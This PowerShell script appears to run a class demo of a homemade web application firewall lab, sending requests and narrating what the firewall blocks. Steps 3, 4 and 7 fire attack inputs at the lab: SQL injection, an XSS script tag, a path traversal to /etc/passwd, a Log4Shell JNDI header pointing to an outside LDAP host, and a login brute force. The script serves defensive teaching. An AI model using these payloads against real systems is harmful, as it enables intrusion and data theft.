<#
.SYNOPSIS
    Runs the class demo (docs/class-demo.md, Part B) step by step, so nothing has to be typed live.

.DESCRIPTION
    Before each step it shows what is about to run and what to say, then waits for Enter.
    Press S then Enter to skip a step, or Q then Enter to quit.
    Run laptop-demo-prep.ps1 first (it joins WAF-Lab-Net and copies the Python demo scripts).
    Steps that run on the Pi use ssh, so they ask for the Pi password.

.EXAMPLE
    .\scripts\run-demo.ps1                 # whole demo, steps 2-11
    .\scripts\run-demo.ps1 -From 8         # start at the honeypot step
    .\scripts\run-demo.ps1 -Only 6         # just the mTLS step
    .\scripts\run-demo.ps1 -NoPause        # run everything without stopping (rehearsal)
#>
[CmdletBinding()]
param(
    [int]$From = 2,
    [int]$Only = 0,
    [switch]$NoPause,
    [string]$Waf = "https://192.168.50.1",
    [string]$PiHost = "pi5@192.168.50.1",
    [string]$LabDir = "C:\Users\joell\waf-lab"
)

$ErrorActionPreference = "Stop"
$ScriptsDir = Join-Path $LabDir "scripts"

function Write-Say([string]$Text) { Write-Host "  SAY: $Text" -ForegroundColor DarkCyan }
function Write-Expect([string]$Text) { Write-Host "  EXPECT: $Text" -ForegroundColor DarkYellow }

function Invoke-Code([string]$Label, [string]$Url, [string[]]$Extra = @()) {
    $code = & curl.exe -k -s -o NUL -m 15 -w "%{http_code}" @Extra $Url
    $color = if ($code -eq "200") { "Green" } elseif ($code -eq "000") { "Red" } else { "Yellow" }
    Write-Host ("  {0,-10} {1}" -f $Label, $code) -ForegroundColor $color
}

function Invoke-Pi([string]$Command, [switch]$Tty) {
    if ($Tty) { & ssh -t $PiHost $Command } else { & ssh $PiHost $Command }
}

function Invoke-Python([string]$Script) {
    $path = Join-Path $ScriptsDir $Script
    if (-not (Test-Path $path)) {
        Write-Host "  $path not found. Run laptop-demo-prep.ps1 first." -ForegroundColor Red
        return
    }
    Push-Location $LabDir
    try { & python $path } finally { Pop-Location }
}

# Plain hashtable: an [ordered] dictionary indexed with an int returns by position, not by key.
$Steps = @{
    2  = @{
        Title  = "Normal traffic passes"
        Expect = "200"
        Say    = "A WAF that blocks real users is useless. Legitimate traffic goes straight through."
        Run    = { Invoke-Code "search" "$Waf/rest/products/search?q=apple" }
    }
    3  = @{
        Title  = "SQL injection is blocked"
        Expect = "403, plus a red event in the dashboard (CRS SQLi, MITRE T1190)"
        Say    = "Each suspicious pattern adds to an anomaly score; at 5 the request is blocked. We run Paranoia Level 2."
        Run    = { Invoke-Code "SQLi" "$Waf/rest/products/search?q=%27%20OR%201=1--" }
    }
    4  = @{
        Title  = "XSS, path traversal and Log4Shell"
        Expect = "three 403s"
        Say    = "Different OWASP Top 10 attack classes, all caught by the same rule engine."
        Run    = {
            Invoke-Code "XSS"  "$Waf/rest/products/search?q=%3Cscript%3Ealert(1)%3C/script%3E"
            Invoke-Code "LFI"  "$Waf/ftp?file=../../../../etc/passwd"
            Invoke-Code "JNDI" "$Waf/" @("-H", 'X-Api-Version: ${jndi:ldap://198.51.100.1/x}')
        }
    }
    5  = @{
        Title  = "Detection-only vs. blocking mode (optional)"
        Expect = "in DETECTION the SQLi is not 403 but still logged"
        Say    = "Teams deploy new rules in detection-only mode first, to tune out false positives."
        Run    = {
            Read-Host "  In the dashboard click MODE: BLOCKING to switch to DETECTION, then press Enter" | Out-Null
            Invoke-Code "SQLi" "$Waf/rest/products/search?q=%27%20OR%201=1--"
            Write-Host "  Now switch the dashboard back to BLOCKING." -ForegroundColor Magenta
        }
    }
    6  = @{
        Title  = "Zero-trust admin area (mutual TLS)"
        Expect = "no cert 403 [mTLS gate], with cert 200"
        Say    = "The device must prove its identity with a certificate signed by our own CA during the TLS handshake."
        Run    = { Invoke-Python "mtls-demo.py" }
    }
    7  = @{
        Title  = "Login brute force gets throttled"
        Expect = "401s, then 429 Too Many Requests (rule 20003)"
        Say    = "The WAF keeps per-IP state, so it spots behaviour across many requests."
        Run    = {
            $body = Join-Path $env:TEMP "waf-demo-login.json"
            Set-Content -Path $body -Value '{"email":"admin@juice-sh.op","password":"guess"}' -Encoding ascii -NoNewline
            foreach ($i in 1..10) {
                Invoke-Code "try $i" "$Waf/rest/user/login" @("-X", "POST", "-H", "Content-Type: application/json", "--data-binary", "@$body")
            }
        }
    }
    8  = @{
        Title  = "Deception: honeypot + canary token"
        Expect = "fake .env with AKIA_CANARY_..., then 403 and a CRITICAL event"
        Say    = "/.env doesn't exist. The WAF routed the attacker to a honeypot that handed out a fake key we watch for."
        Run    = {
            Write-Host "  Attacker requests /.env ..." -ForegroundColor Gray
            $leak = (& curl.exe -k -s -m 15 "$Waf/.env") -join "`n"
            Write-Host $leak
            $key = [regex]::Match($leak, 'AKIA_CANARY_[A-Za-z0-9_]+').Value
            if (-not $key) { Write-Host "  No canary key in the response." -ForegroundColor Red; return }
            Write-Host "`n  Stolen key: $key" -ForegroundColor Magenta
            Start-Sleep -Seconds 5
            Write-Host "  Attacker uses the stolen key ..." -ForegroundColor Gray
            Invoke-Code "canary" "$Waf/rest/user/whoami" @("-H", "Authorization: Bearer $key")
            Write-Host "  Your laptop is now PoW-gated (curl gets 302). That's expected." -ForegroundColor Gray
            $show = Read-Host "  Show a real kernel ban? Click 'Honeypot Canary' in the Attack Launcher first, then type y (Enter to skip)"
            if ($show -eq "y") { Invoke-Pi "sudo nft list set inet waf_defense blackhole_ipv4" -Tty }
        }
    }
    9  = @{
        Title  = "Behaviour analytics (UBA) + Proof-of-Work gate"
        Expect = "UBA table shows risk scores and tags; the challenge page solves a puzzle"
        Say    = "45 points means a Proof-of-Work challenge, 80 an L7 ban, 95 a kernel drop."
        Run    = {
            Write-Host "  In the dashboard Attack Launcher click 'Robotic Cadence' and 'Sequential IDOR'." -ForegroundColor Magenta
            Write-Host "  Point at the UBA table. You can Block/Unblock an IP here (launcher attacks show as 172.x)." -ForegroundColor Magenta
            Read-Host "  Press Enter to open the challenge page" | Out-Null
            Start-Process "$Waf/__waf_challenge"
        }
    }
    10 = @{
        Title  = "Nobody can go around the WAF"
        Expect = "direct to origin: 403"
        Say    = "The app only accepts requests with a secret header the WAF adds, and its firewall only accepts the Pi."
        Run    = { Invoke-Pi 'curl -s -m 5 -o /dev/null -w "direct to origin: %{http_code}\n" http://10.0.0.2:3000/' }
    }
    11 = @{
        Title  = "Automated purple-team run (finale)"
        Expect = "20 scenarios with PASS/FAIL, report in reports\waf-uba-forensic-report.md"
        Say    = "Defence has to be tested continuously. This suite replays all the attacks and grades the WAF."
        Run    = {
            Write-Host "  Resetting the lab first (clears the PoW gate from steps 8-9) ..." -ForegroundColor Gray
            Invoke-Pi "cd ~/Web-App-Firewall-Project && ./scripts/reset-demo.sh | tail -n 3"
            Write-Host "  If the dashboard stalls, refresh it." -ForegroundColor Gray
            Invoke-Python "purple-team-suite.py"
        }
    }
}

$selected = if ($Only) { @($Only) } else { @($Steps.Keys | Where-Object { $_ -ge $From } | Sort-Object) }
foreach ($n in $selected) {
    $s = $Steps[$n]
    if (-not $s) { Write-Host "No step $n (valid: 2-11)." -ForegroundColor Red; continue }
    Write-Host ""
    Write-Host ("=" * 70) -ForegroundColor DarkGray
    Write-Host " STEP $n - $($s.Title)" -ForegroundColor Cyan
    Write-Expect $s.Expect
    Write-Say $s.Say
    if (-not $NoPause) {
        $answer = Read-Host "  [Enter] run   [S] skip   [Q] quit"
        if ($answer -match '^[qQ]') { break }
        if ($answer -match '^[sS]') { continue }
    }
    & $s.Run
}
Write-Host "`nDemo finished." -ForegroundColor Green
